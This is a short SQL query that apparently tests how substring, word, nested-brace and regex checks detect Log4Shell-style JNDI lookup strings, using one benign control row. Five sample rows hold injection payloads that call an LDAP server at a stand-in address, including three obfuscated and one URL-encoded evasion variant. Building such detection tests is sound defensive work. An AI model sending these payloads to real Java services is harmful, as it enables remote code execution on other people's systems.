SELECT id, payload,
  search_substring(payload, 'jndi:', case => 'insensitive') AS substring_jndi,
  search_word(payload, 'jndi', case => 'insensitive') AS word_jndi,
  contains(payload, '${${') AS nested,
  payload RLIKE '(?i)\\$\\{(\\$\\{[^}]*\\}|[^}])*:' AS any_lookup
FROM VALUES
  (1, r'${jndi:ldap://203.0.113.7/a}'),
  (2, r'${${lower:j}ndi:ldap://203.0.113.7/a}'),
  (3, r'${${::-j}${::-n}${::-d}${::-i}:ldap://203.0.113.7/a}'),
  (4, r'${${env:NOPE:-j}ndi:ldap://203.0.113.7/a}'),
  (5, r'%24%7Bjndi:ldap://203.0.113.7/a%7D'),
  (6, r'GET /health HTTP/1.1') AS t(id, payload)
ORDER BY id
